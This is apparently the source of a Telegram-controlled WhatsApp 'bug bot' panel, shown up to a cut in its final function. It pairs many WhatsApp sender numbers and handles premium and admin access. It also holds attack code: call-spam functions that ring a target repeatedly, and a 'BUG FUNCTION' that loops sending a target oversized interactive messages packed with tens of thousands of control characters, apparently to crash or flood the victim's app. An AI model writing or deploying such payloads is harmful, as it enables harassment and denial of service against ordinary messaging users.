const {
  default: makeWASocket,
  useMultiFileAuthState,
  downloadContentFromMessage,
  emitGroupParticipantsUpdate,
  emitGroupUpdate,
  generateWAMessageContent,
  generateWAMessage,
  makeInMemoryStore,
  prepareWAMessageMedia,
  generateWAMessageFromContent,
  MediaType,
  areJidsSameUser,
  WAMessageStatus,
  downloadAndSaveMediaMessage,
  AuthenticationState,
  GroupMetadata,
  initInMemoryKeyStore,
  getContentType,
  MiscMessageGenerationOptions,
  useSingleFileAuthState,
  BufferJSON,
  WAMessageProto,
  MessageOptions,
  WAFlag,
  WANode,
  WAMetric,
  ChatModification,
  MessageTypeProto,
  WALocationMessage,
  ReconnectMode,
  WAContextInfo,
  proto,
  WAGroupMetadata,
  ProxyAgent,
  waChatKey,
  MimetypeMap,
  MediaPathMap,
  WAContactMessage,
  WAContactsArrayMessage,
  WAGroupInviteMessage,
  WATextMessage,
  WAMessageContent,
  WAMessage,
  BaileysError,
  WA_MESSAGE_STATUS_TYPE,
  MediaConnInfo,
  URL_REGEX,
  WAUrlInfo,
  WA_DEFAULT_EPHEMERAL,
  WAMediaUpload,
  jidDecode, 
  encodeWAMessage, 
  encodeSignedDeviceIdentity,
  mentionedJid,
  processTime,
  Browser,
  MessageType,
  Presence,
  WA_MESSAGE_STUB_TYPES,
  Mimetype,
  relayWAMessage,
  Browsers,
  GroupSettingChange,
  DisconnectReason,
  WASocket,
  getStream,
  WAProto,
  isBaileys,
  AnyMessageContent,
  fetchLatestBaileysVersion,
  templateMessage,
  InteractiveMessage,
  Header,
} = require('@whiskeysockets/baileys');
const fs = require("fs-extra");
const JsConfuser = require("js-confuser");
const P = require("pino");
const pino = require("pino");
const crypto = require("crypto");
const FormData = require('form-data');
const path = require("path");
const sessions = new Map();
const readline = require("readline");
const cd = "cooldown.json";
const axios = require("axios");
const chalk = require("chalk");
const {
Boom
} = require('@hapi/boom');
const config = require("./config.js");
const RizzImg = fs.readFileSync("./Media/image.png");
const TelegramBot = require("node-telegram-bot-api");
const BOT_TOKEN = config.BOT_TOKEN;
const BOT_NAME = config.BOT_NAME || "BXT";
const BOT_DEVELOPER = config.BOT_DEVELOPER || "@ekryaa";
const BOT_VERSION = config.BOT_VERSION || "1.0";
const BOT_TIPE = config.BOT_TIPE || "Main Bot";
const BOT_PLATFORM = config.BOT_PLATFORM || "Telegram";
const BOT_STATUS = config.BOT_STATUS || "Online";
const OWNER_URL = config.OWNER_URL || `https://t.me/${BOT_DEVELOPER.replace(/^@/, "")}`;
const START_AUDIO = config.START_AUDIO || "";
const START_IMG = config.START_IMG || "";

const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./sessions/active_sessions.json";

// ============ FIXED: Initialize with empty array and proper error handling ============ //
let premiumUsers = [];
let adminUsers = [];

// Load data safely
function loadPremiumUsers() {
  try {
    if (fs.existsSync("./Database/premium.json")) {
      const data = fs.readFileSync("./Database/premium.json", "utf8");
      const parsed = JSON.parse(data);
      premiumUsers = Array.isArray(parsed) ? parsed : [];
    } else {
      premiumUsers = [];
    }
  } catch (error) {
    console.error("Error loading premium users:", error);
    premiumUsers = [];
  }
  return premiumUsers;
}

function loadAdminUsers() {
  try {
    if (fs.existsSync("./Database/admin.json")) {
      const data = fs.readFileSync("./Database/admin.json", "utf8");
      const parsed = JSON.parse(data);
      adminUsers = Array.isArray(parsed) ? parsed : [];
    } else {
      adminUsers = [];
    }
  } catch (error) {
    console.error("Error loading admin users:", error);
    adminUsers = [];
  }
  return adminUsers;
}

// Load initial data
loadPremiumUsers();
loadAdminUsers();

// ============ USERS REGISTRY (FOR BROADCAST) ============ //
const USERS_FILE = "./Database/users.json";

function ensureUsersFile() {
  if (!fs.existsSync("./Database")) fs.mkdirSync("./Database", { recursive: true });
  if (!fs.existsSync(USERS_FILE)) fs.writeFileSync(USERS_FILE, JSON.stringify([], null, 2));
}

ensureUsersFile();

function loadUsers() {
  try {
    return JSON.parse(fs.readFileSync(USERS_FILE));
  } catch {
    return [];
  }
}

function saveUsers(users) {
  fs.writeFileSync(USERS_FILE, JSON.stringify(users, null, 2));
}

function registerUser(msg) {
  if (!msg?.from?.id) return;
  const users = loadUsers();
  if (!users.includes(msg.from.id)) {
    users.push(msg.from.id);
    saveUsers(users);
  }
}

// User Senders Database
const USER_SENDERS_FILE = "./Database/user_senders.json";
let userSenders = {};

function ensureFileExists(filePath, defaultData = []) {
  if (!fs.existsSync(filePath)) {
    fs.writeFileSync(filePath, JSON.stringify(defaultData, null, 2));
  }
}

function ensureUserSendersFile() {
  if (!fs.existsSync(USER_SENDERS_FILE)) {
    fs.writeFileSync(USER_SENDERS_FILE, JSON.stringify({}, null, 2));
  }
  try {
    userSenders = JSON.parse(fs.readFileSync(USER_SENDERS_FILE));
  } catch {
    userSenders = {};
  }
}

// Initialize all files
ensureFileExists("./Database/premium.json", []);
ensureFileExists("./Database/admin.json", []);
ensureUserSendersFile();

function savePremiumUsers() {
  try {
    fs.writeFileSync("./Database/premium.json", JSON.stringify(premiumUsers, null, 2));
  } catch (error) {
    console.error("Error saving premium users:", error);
  }
}

function saveAdminUsers() {
  try {
    fs.writeFileSync("./Database/admin.json", JSON.stringify(adminUsers, null, 2));
  } catch (error) {
    console.error("Error saving admin users:", error);
  }
}

function saveUserSenders() {
  try {
    fs.writeFileSync(USER_SENDERS_FILE, JSON.stringify(userSenders, null, 2));
  } catch (error) {
    console.error("Error saving user senders:", error);
  }
}

// Function to monitor file changes with safe updates
function watchFile(filePath, updateCallback) {
  try {
    fs.watch(filePath, (eventType) => {
      if (eventType === "change") {
        setTimeout(() => { // Small delay to ensure file is fully written
          try {
            if (fs.existsSync(filePath)) {
              const updatedData = JSON.parse(fs.readFileSync(filePath));
              if (Array.isArray(updatedData)) {
                updateCallback(updatedData);
                console.log(`File ${filePath} updated successfully.`);
              }
            }
          } catch (error) {
            console.error(`watchFile error for ${filePath}:`, error);
          }
        }, 100);
      }
    });
  } catch (error) {
    console.error(`Failed to watch file ${filePath}:`, error);
  }
}

watchFile("./Database/premium.json", (data) => {
  premiumUsers = Array.isArray(data) ? data : [];
});
watchFile("./Database/admin.json", (data) => {
  adminUsers = Array.isArray(data) ? data : [];
});

startBot();
initializeWhatsAppConnections();

// --- Rich Message (telekaf) ---
let bot;
try {
  const { createRichBot } = require('./lib/richBot');
  bot = createRichBot(BOT_TOKEN);
  if (typeof bot._launch === 'function') bot._launch();
  console.log(chalk.cyan.bold('✅ Mode: Rich Message (telekaf)'));
} catch (e) {
  console.error('Rich bot gagal, fallback node-telegram-bot-api:', e.message || e);
  bot = new TelegramBot(BOT_TOKEN, { polling: true });
}

bot.on && bot.on("polling_error", (err) => {
  console.error("TELEGRAM POLLING ERROR:", err?.code, err?.message, err?.response?.body || "");
});

function startBot() {
  console.log(chalk.red(`
⠀⠀⠀⣠⠂⢀⣠⡴⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⢤⣄⠀⠐⣄⠀⠀⠀
⠀⢀⣾⠃⢰⣿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣿⡆⠸⣧⠀⠀
⢀⣾⡇⠀⠘⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⠁⠀⢹⣧⠀
⢸⣿⠀⠀⠀⢹⣷⣀⣤⣤⣀⣀⣠⣶⠂⠰⣦⡄⢀⣤⣤⣀⣀⣾⠇⠀⠀⠈⣿⡆
⣿⣿⠀⠀⠀⠀⠛⠛⢛⣛⣛⣿⣿⣿⣶⣾⣿⣿⣿⣛⣛⠛⠛⠛⠀⠀⠀⠀⣿⣷
⣿⣿⣀⣀⠀⠀⢀⣴⣿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀⠀⠀⣀⣠⣿⣿
⠛⠻⠿⠿⣿⣿⠟⣫⣶⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣙⠿⣿⣿⠿⠿⠛⠋
⠀⠀⠀⠀⠀⣠⣾⠟⣯⣾⠟⣻⣿⣿⣿⣿⣿⣿⡟⠻⣿⣝⠿⣷⣌⠀⠀⠀⠀⠀
⠀⠀⢀⣤⡾⠛⠁⢸⣿⠇⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⢹⣿⠀⠈⠻⣷⣄⡀⠀⠀
⢸⣿⡿⠋⠀⠀⠀⢸⣿⠀⠀⢿⣿⣿⣿⣿⣿⣿⡟⠀⢸⣿⠆⠀⠀⠈⠻⣿⣿⡇
⢸⣿⡇⠀⠀⠀⠀⢸⣿⡀⠀⠘⣿⣿⣿⣿⣿⡿⠁⠀⢸⣿⠀⠀⠀⠀⠀⢸⣿⡇
⢸⣿⡇⠀⠀⠀⠀⢸⣿⡇⠀⠀⠈⢿⣿⣿⡿⠁⠀⠀⢸⣿⠀⠀⠀⠀⠀⣼⣿⠃
⠈⣿⣷⠀⠀⠀⠀⢸⣿⡇⠀⠀⠀⠈⢻⠟⠁⠀⠀⠀⣼⣿⡇⠀⠀⠀⠀⣿⣿⠀
⠀⢿⣿⡄⠀⠀⠀⢸⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⢰⣿⡟⠀
⠀⠈⣿⣷⠀⠀⠀⢸⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⠃⠀⠀⢀⣿⡿⠁⠀
⠀⠀⠈⠻⣧⡀⠀⠀⢻⣿⣇⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⡟⠀⠀⢀⣾⠟⠁⠀⠀
⠀⠀⠀⠀⠀⠁⠀⠀⠈⢿⣿⡆⠀⠀⠀⠀⠀⠀⣸⣿⡟⠀⠀⠀⠉⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢿⣄⠀⠀⠀⠀⣰⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠆⠀⠀⠐⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀

   `));
  console.log(chalk.cyan("🔧 WhatsApp Bot Panel - Auto-reconnect Enabled"));
}


let sock;

function saveActiveSessions(botNumber) {
  try {
    fs.ensureDirSync(SESSIONS_DIR);
    const existing = fs.existsSync(SESSIONS_FILE)
      ? JSON.parse(fs.readFileSync(SESSIONS_FILE))
      : [];
    const sessionsList = [...new Set([...existing, botNumber])];
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessionsList, null, 2));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(chalk.blue(`🔌 Found ${activeNumbers.length} active WhatsApp sessions`));

      for (const botNumber of activeNumbers) {
        console.log(chalk.cyan(`🔄 Connecting WhatsApp: ${botNumber}`));
        const sessionDir = createSessionDir(botNumber);
        
        // Check if session files exist
        if (!fs.existsSync(path.join(sessionDir, 'creds.json'))) {
          console.log(chalk.yellow(`⚠️ No session file for ${botNumber}, skipping...`));
          continue;
        }
        
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

        const socket = makeWASocket({
          auth: state,
          printQRInTerminal: false,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
          syncFullHistory: true,
          markOnlineOnConnect: true,
          connectTimeoutMs: 60000,
          keepAliveIntervalMs: 10000,
          generateHighQualityLinkPreview: true,
          version: [2, 3000, 1035194821],
          browser: ["Ubuntu", "Chrome", "20.0.04"],
        });

        socket.ev.on("connection.update", async (update) => {
          const { connection, lastDisconnect } = update;
          
          if (connection === "open") {
            console.log(chalk.green(`✅ ${botNumber} connected successfully!`));
            sessions.set(botNumber, socket);
          } else if (connection === "close") {
            const reason = new Boom(lastDisconnect?.error)?.output.statusCode;
            console.log(`Connection closed for ${botNumber}, reason: ${reason}`);
            
            if (reason === DisconnectReason.badSession) {
              console.log(chalk.red(`❌ Bad session for ${botNumber}, removing...`));
              sessions.delete(botNumber);
            } else if (reason === DisconnectReason.connectionClosed || 
                       reason === DisconnectReason.connectionLost || 
                       reason === DisconnectReason.timedOut) {
              console.log(chalk.yellow(`⚠️ ${botNumber} disconnected, will auto-reconnect...`));
              sessions.delete(botNumber);
              // Auto-reconnect after delay
              setTimeout(() => reconnectSingleSession(botNumber), 5000);
            } else if (reason === DisconnectReason.loggedOut) {
              console.log(chalk.red(`❌ ${botNumber} logged out, cleaning up...`));
              sessions.delete(botNumber);
              try {
                fs.rmSync(sessionDir, { recursive: true, force: true });
              } catch (error) {
                console.error("Error deleting session:", error);
              }
            } else if (reason === DisconnectReason.restartRequired) {
              console.log(chalk.yellow(`⚠️ ${botNumber} needs restart, reconnecting...`));
              sessions.delete(botNumber);
              setTimeout(() => reconnectSingleSession(botNumber), 2000);
            } else {
              console.log(chalk.yellow(`⚠️ ${botNumber} disconnected (unknown reason: ${reason}), attempting reconnect...`));
              sessions.delete(botNumber);
              setTimeout(() => reconnectSingleSession(botNumber), 5000);
            }
          }
        });

        socket.ev.on("creds.update", saveCreds);
        
        // Don't wait for connection - let them connect in parallel
        // Just add a small delay between starting connections
        await new Promise(resolve => setTimeout(resolve, 1000));
      }
    }
    
    console.log(chalk.green(`🎉 WhatsApp connections initialized. Total sessions: ${sessions.size}`));
    
    // Set up periodic health check
    setInterval(() => {
      const activeCount = Array.from(sessions.values()).filter(s => s.user).length;
      console.log(chalk.blue(`📊 Connection Health: ${activeCount}/${sessions.size} active`));
    }, 5 * 60 * 1000); // Log every 5 minutes
    
  } catch (error) {
    console.error("Error initializing WhatsApp connections:", error);
  }
}

// Add this helper function for reconnecting a single session
async function reconnectSingleSession(botNumber) {
  try {
    const sessionDir = createSessionDir(botNumber);
    
    if (!fs.existsSync(path.join(sessionDir, 'creds.json'))) {
      console.log(chalk.gray(`⏭️ No session file for ${botNumber}, cannot reconnect`));
      return false;
    }
    
    console.log(chalk.cyan(`🔄 Auto-reconnecting ${botNumber}...`));
    
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    
    const newSock = makeWASocket({
      auth: state,
      printQRInTerminal: false,
      logger: P({ level: "silent" }),
      defaultQueryTimeoutMs: undefined,
      syncFullHistory: true,
      markOnlineOnConnect: true,
      connectTimeoutMs: 60000,
      keepAliveIntervalMs: 10000,
      version: [2, 3000, 1035194821],
      browser: ["Ubuntu", "Chrome", "20.0.04"],
    });
    
    newSock.ev.on("connection.update", async (update) => {
      const { connection, lastDisconnect } = update;
      
      if (connection === "open") {
        console.log(chalk.green(`✅ ${botNumber} auto-reconnected!`));
        sessions.set(botNumber, newSock);
        saveActiveSessions(botNumber);
      } else if (connection === "close") {
        const reason = new Boom(lastDisconnect?.error)?.output.statusCode;
        if (reason !== DisconnectReason.loggedOut && reason !== DisconnectReason.badSession) {
          console.log(chalk.yellow(`⚠️ ${botNumber} auto-reconnect failed, will retry...`));
          setTimeout(() => reconnectSingleSession(botNumber), 10000);
        }
      }
    });
    
    newSock.ev.on("creds.update", saveCreds);
    
    return true;
  } catch (error) {
    console.error(chalk.red(`⚠️ Auto-reconnect failed for ${botNumber}:`, error.message));
    return false;
  }
}

function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot
  .sendMessage(
    chatId,
    `\`\`\`
◇ Pairing process to number ${botNumber}.....
\`\`\``,
    { parse_mode: "Markdown" }
  )
  .then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

  const socket = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
    syncFullHistory: true,
    markOnlineOnConnect: true,
    connectTimeoutMs: 60000,
    keepAliveIntervalMs: 10000,
    generateHighQualityLinkPreview: true,
    patchMessageBeforeSending: (message) => {
      const requiresPatch = !!(
        message.buttonsMessage ||
        message.templateMessage ||
        message.listMessage
      );
      if (requiresPatch) {
        message = {
          viewOnceMessage: {
            message: {
              messageContextInfo: {
                deviceListMetadataVersion: 2,
                deviceListMetadata: {},
              },
              ...message,
            },
          },
        };
      }
      return message;
    },
    version: [2, 3000, 1035194821],
    browser: ["Ubuntu", "Chrome", "20.0.04"],
  });

  socket.ev.on("connection.update", async (update) => {
  const { connection, lastDisconnect } = update;

  if (connection === "close") {
    const statusCode = lastDisconnect?.error?.output?.statusCode;
    
    if (statusCode === DisconnectReason.badSession) {
      await bot.editMessageText(
        `\`\`\`◇ Invalid Session File for ${botNumber}. Please delete session and reconnect.\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
      try {
        fs.rmSync(sessionDir, { recursive: true, force: true });
      } catch (error) {
        console.error("Error deleting session:", error);
      }
    } else if (statusCode === DisconnectReason.connectionClosed || 
               statusCode === DisconnectReason.connectionLost || 
               statusCode === DisconnectReason.timedOut) {
      console.log(`◇ Connection lost for ${botNumber}, reconnecting....`);
      setTimeout(() => connectToWhatsApp(botNumber, chatId), 2000);
    } else if (statusCode === DisconnectReason.loggedOut) {
      await bot.editMessageText(
        `\`\`\`◇ ${botNumber} logged out. Session deleted.\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
      try {
        fs.rmSync(sessionDir, { recursive: true, force: true });
        sessions.delete(botNumber);
      } catch (error) {
        console.error("Error deleting session:", error);
      }
    } else if (statusCode === DisconnectReason.restartRequired) {
      await bot.editMessageText(
        `\`\`\`◇ Restart required for ${botNumber}, reconnecting....\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
      setTimeout(() => connectToWhatsApp(botNumber, chatId), 2000);
    } else if (statusCode === 405) {
      await bot.editMessageText(
        `\`\`\`◇ Error 405 for ${botNumber}, requesting new pairing...\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
      setTimeout(() => connectToWhatsApp(botNumber, chatId), 2000);
    } else {
      console.log(`◇ Connection closed for ${botNumber} (Code: ${statusCode}), reconnecting...`);
      setTimeout(() => connectToWhatsApp(botNumber, chatId), 2000);
    }
  } else if (connection === "open") {
    sessions.set(botNumber, socket);
    saveActiveSessions(botNumber);
    await bot.editMessageText(
      `\`\`\`◇ ${botNumber} connected successfully!\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMessage,
        parse_mode: "Markdown",
      }
    );
    console.log(chalk.green(`✅ ${botNumber} connected!`));
  } else if (connection === "connecting") {
    await new Promise((resolve) => setTimeout(resolve, 1000));
    try {
      if (!fs.existsSync(`${sessionDir}/creds.json`)) {
        const code = await socket.requestPairingCode(botNumber);
        const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
        await bot.editMessageText(
          `
\`\`\`◇ Pairing code for ${botNumber}\`\`\`
Code : ${formattedCode}`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
      }
    } catch (error) {
      console.error("Error requesting pairing code:", error);
    }
  }
});

  socket.ev.on("creds.update", saveCreds);

  return socket;
}

async function reconnectAllSessions() {
  console.log(chalk.blue("🔌 Attempting to reconnect all sessions..."));
  
  ensureUserSendersFile();
  
  // Collect all unique sender numbers
  const allSenderNumbers = new Set();
  
  // Add from active_sessions.json
  if (fs.existsSync(SESSIONS_FILE)) {
    try {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      activeNumbers.forEach(num => allSenderNumbers.add(num));
    } catch (error) {
      console.error("Error reading active sessions:", error);
    }
  }
  
  // Add from user senders
  for (const userId in userSenders) {
    userSenders[userId].forEach(num => allSenderNumbers.add(num));
  }
  
  console.log(chalk.yellow(`📱 Found ${allSenderNumbers.size} sender numbers to reconnect`));
  
  let successfulReconnects = 0;
  
  for (const botNumber of allSenderNumbers) {
    try {
      const sessionDir = createSessionDir(botNumber);
      
      // Check if session files exist
      if (fs.existsSync(path.join(sessionDir, 'creds.json'))) {
        console.log(chalk.cyan(`🔄 Reconnecting ${botNumber}...`));
        
        const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
        
        const newSock = makeWASocket({
          auth: state,
          printQRInTerminal: false,
          logger: P({ level: "silent" }),
          defaultQueryTimeoutMs: undefined,
          syncFullHistory: true,
          markOnlineOnConnect: true,
          connectTimeoutMs: 60000,
          keepAliveIntervalMs: 10000,
          version: [2, 3000, 1035194821],
          browser: ["Ubuntu", "Chrome", "20.0.04"],
        });
        
        newSock.ev.on("connection.update", async (update) => {
          const { connection, lastDisconnect } = update;
          
          if (connection === "open") {
            console.log(chalk.green(`✅ ${botNumber} reconnected successfully!`));
            sessions.set(botNumber, newSock);
            successfulReconnects++;
            saveActiveSessions(botNumber);
          } else if (connection === "close") {
            const statusCode = lastDisconnect?.error?.output?.statusCode;
            
            if (statusCode === DisconnectReason.badSession) {
              console.log(chalk.red(`❌ Bad session for ${botNumber}, removing...`));
              sessions.delete(botNumber);
            } else if (statusCode === DisconnectReason.connectionClosed || 
                       statusCode === DisconnectReason.connectionLost || 
                       statusCode === DisconnectReason.timedOut ||
                       statusCode === DisconnectReason.restartRequired) {
              console.log(chalk.yellow(`⚠️ ${botNumber} disconnected, will auto-reconnect...`));
              sessions.delete(botNumber);
              // Auto-reconnect after 5 seconds
              setTimeout(() => reconnectSession(botNumber), 5000);
            } else if (statusCode === DisconnectReason.loggedOut) {
              console.log(chalk.red(`❌ ${botNumber} logged out, removing session...`));
              sessions.delete(botNumber);
              try {
                fs.rmSync(sessionDir, { recursive: true, force: true });
              } catch (error) {
                console.error("Error deleting session:", error);
              }
            } else {
              console.log(chalk.yellow(`⚠️ ${botNumber} disconnected (Code: ${statusCode})`));
              sessions.delete(botNumber);
            }
          }
        });
        
        newSock.ev.on("creds.update", saveCreds);
        
        // Wait between reconnections
        await new Promise(resolve => setTimeout(resolve, 1000));
      } else {
        console.log(chalk.gray(`⏭️ No session found for ${botNumber}, skipping...`));
      }
    } catch (error) {
      console.error(chalk.red(`⚠️ Failed to reconnect ${botNumber}:`, error.message));
    }
  }
  
  console.log(chalk.green(`🎉 Reconnected ${successfulReconnects}/${allSenderNumbers.size} sessions`));
  return successfulReconnects;
}

// Add a separate function for reconnecting a single session
async function reconnectSession(botNumber) {
  try {
    const sessionDir = createSessionDir(botNumber);
    
    if (!fs.existsSync(path.join(sessionDir, 'creds.json'))) {
      console.log(chalk.gray(`⏭️ No session file for ${botNumber}, cannot reconnect`));
      return false;
    }
    
    console.log(chalk.cyan(`🔄 Auto-reconnecting ${botNumber}...`));
    
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    
    const newSock = makeWASocket({
      auth: state,
      printQRInTerminal: false,
      logger: P({ level: "silent" }),
      defaultQueryTimeoutMs: undefined,
      syncFullHistory: true,
      markOnlineOnConnect: true,
      connectTimeoutMs: 60000,
      keepAliveIntervalMs: 10000,
      version: [2, 3000, 1035194821],
      browser: ["Ubuntu", "Chrome", "20.0.04"],
    });
    
    newSock.ev.on("connection.update", async (update) => {
      const { connection, lastDisconnect } = update;
      
      if (connection === "open") {
        console.log(chalk.green(`✅ ${botNumber} auto-reconnected!`));
        sessions.set(botNumber, newSock);
        saveActiveSessions(botNumber);
      } else if (connection === "close") {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        if (statusCode !== DisconnectReason.loggedOut) {
          console.log(chalk.yellow(`⚠️ ${botNumber} auto-reconnect failed, retrying in 10s...`));
          setTimeout(() => reconnectSession(botNumber), 10000);
        }
      }
    });
    
    newSock.ev.on("creds.update", saveCreds);
    
    return true;
  } catch (error) {
    console.error(chalk.red(`⚠️ Auto-reconnect failed for ${botNumber}:`, error.message));
    return false;
  }
}

const startTime = Math.floor(Date.now() / 1000);

//~Runtime🗑️🔧
function getBotRuntime() {
  const s = Math.floor(process.uptime());
  const h = Math.floor(s / 3600);
  const m = Math.floor((s % 3600) / 60);
  const sec = s % 60;
  return `${h}h ${m}m ${sec}s`;
}

//~Get Speed Bots🔧🗑️
function getSpeed() {
  const startTime = process.hrtime();
  return getBotSpeed(startTime);
}

//~ Date Now
function getCurrentDate() {
  const now = new Date();
  const options = {
    weekday: "long",
    year: "numeric",
    month: "long",
    day: "numeric",
  };
  return now.toLocaleDateString("en-US", options);
}

function getRandomImage() {
  const images = [
    "https://files.catbox.moe/fvapo6.png",
  ];
  return images[Math.floor(Math.random() * images.length)];
}

// ~ Cooldown

let cooldownData = fs.existsSync(cd)
  ? JSON.parse(fs.readFileSync(cd))
  : { time: 5 * 60 * 1000, users: {} };

function saveCooldown() {
  fs.writeFileSync(cd, JSON.stringify(cooldownData, null, 2));
}

function checkCooldown(userId) {
  if (cooldownData.users[userId]) {
    const remainingTime =
      cooldownData.time - (Date.now() - cooldownData.users[userId]);
    if (remainingTime > 0) {
      return Math.ceil(remainingTime / 1000);
    }
  }
  cooldownData.users[userId] = Date.now();
  saveCooldown();
  setTimeout(() => {
    delete cooldownData.users[userId];
    saveCooldown();
  }, cooldownData.time);
  return 0;
}

function setCooldown(timeString) {
  const match = timeString.match(/(\d+)([smh])/);
  if (!match) return "Wrong format! Use example: /setcd 5m";

  let [_, value, unit] = match;
  value = parseInt(value);

  if (unit === "s") cooldownData.time = value * 1000;
  else if (unit === "m") cooldownData.time = value * 60 * 1000;
  else if (unit === "h") cooldownData.time = value * 60 * 60 * 1000;

  saveCooldown();
  return `Cooldown set to ${value}${unit}`;
}

// ============ FIXED: Safe premium status check ============ //
function getPremiumStatus(userId) {
  // Make sure premiumUsers is an array
  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  const user = users.find((user) => user && String(user.id) === String(userId));
  if (user && user.expiresAt && new Date(user.expiresAt) > new Date()) {
    return `Yes - ${new Date(user.expiresAt).toLocaleString("en-US")}`;
  }
  try {
    if (bot && typeof bot.__isFreeMode === "function" && bot.__isFreeMode()) {
      return "Yes - Free Mode (sab ke liye open)";
    }
  } catch (_) {}
  return "No - No active time";
}

async function getWhatsAppChannelInfo(link) {
  if (!link.includes("https://whatsapp.com/channel/"))
    return { error: "Invalid link!" };

  let channelId = link.split("https://whatsapp.com/channel/")[1];
  try {
    let res = await sock.newsletterMetadata("invite", channelId);
    return {
      id: res.id,
      name: res.name,
      subscribers: res.subscribers,
      status: res.state,
      verified: res.verification == "VERIFIED" ? "Verified" : "Not",
    };
  } catch (err) {
    return { error: "Failed to fetch data! Make sure channel is valid." };
  }
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

// DeepSeek API function
async function queryDeepSeek(prompt) {
  try {
    const response = await fetch(`https://sastalikes.store/deepseek.php?text=${encodeURIComponent(prompt)}`);
    
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    
    const data = await response.text();
    
    // Check if response is valid
    if (!data || data.includes('error') || data.trim() === '') {
      throw new Error('Empty or invalid response from DeepSeek');
    }
    
    return data.trim();
  } catch (error) {
    console.error('DeepSeek API Error:', error.message);
    return `❌ DeepSeek Error: ${error.message}`;
  }
}

// ChatGPT API function
async function queryChatGPT(prompt) {
  try {
    const response = await fetch(`https://sastalikes.store/gpt.php?text=${encodeURIComponent(prompt)}`);
    
    if (!response.ok) {
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    
    const data = await response.text();
    
    // Check if response is valid
    if (!data || data.includes('error') || data.trim() === '') {
      throw new Error('Empty or invalid response from ChatGPT');
    }
    
    return data.trim();
  } catch (error) {
    console.error('ChatGPT API Error:', error.message);
    return `❌ ChatGPT Error: ${error.message}`;
  }
}

async function spamcall(target) {
  const sock = makeWASocket({
    printQRInTerminal: false,
  });

  try {
    console.log(`📞 Sending call to ${target}`);

    // Send call request
    await sock.query({
      tag: "call",
      json: ["action", "call", "call", { id: `${target}` }],
    });

    console.log(`✅ Successfully sent call to ${target}`);
  } catch (err) {
    console.error(`⚠️ Failed to send call to ${target}:`, err);
  } finally {
    sock.ev.removeAllListeners();
    sock.ws.close();
  }
}

async function sendOfferCall(target) {
  try {
    await sock.offerCall(target);
    console.log(chalk.white.bold(`Success Send Offer Call To Target`));
  } catch (error) {
    console.error(chalk.white.bold(`Failed Send Offer Call To Target:`, error));
  }
}

async function sendOfferVideoCall(target) {
  try {
    await sock.offerCall(target, {
      video: true,
    });
    console.log(chalk.white.bold(`Success Send Offer Video Call To Target`));
  } catch (error) {
    console.error(
      chalk.white.bold(`Failed Send Offer Video Call To Target:`, error)
    );
  }
}
//-------------------BUG FUNCTION----------------------\\
async function nonampq(sock, target) {
  const OPTS = {};
  let sent = 0;

  for (let i = 0; i < 100; i++) {
    try {
      const messagePayload = {
        interactiveMessage: {
          header: {
            title: "\u000F".repeat(50000),
            subtitle: "\u000F".repeat(50000),
            bloksWidget: {
              uuid: "\u000F".repeat(50000),
              data: "[".repeat(50001),
              type: "\u000F".repeat(50000),
              fallback: "\u000F".repeat(50000)
            }
          },
          body: { text: "\u000F" },
          nativeFlowMessage: {
            buttons: "[".repeat(50000)
          }
        }
      };

      await sock.relayMessage(target, messagePayload, OPTS);
      sent++;
      
      // ✅ FIXED: Backticks hata kar quotes aur plus (+) ka istemal kiya gaya hai
      console.log("[mf] ok(" + sent + ")");
    } catch (e) {
